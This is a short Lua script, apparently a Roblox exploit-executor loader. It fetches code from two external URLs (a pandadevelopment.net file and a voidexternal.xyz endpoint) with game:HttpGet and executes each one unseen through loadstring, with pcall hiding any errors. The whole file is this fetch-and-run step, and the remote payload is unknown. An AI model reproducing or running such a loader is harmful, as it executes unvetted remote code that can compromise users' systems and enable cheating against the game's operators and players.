local scripts = {
    "https://vss.pandadevelopment.net/virtual/file/cab8fb76e91046c8",
    "https://voidexternal.xyz/api/7judla3j.lua"
}

for _, url in pairs(scripts) do
    pcall(function()
        loadstring(game:HttpGet(url))()
    end)
    task.wait(1)
end
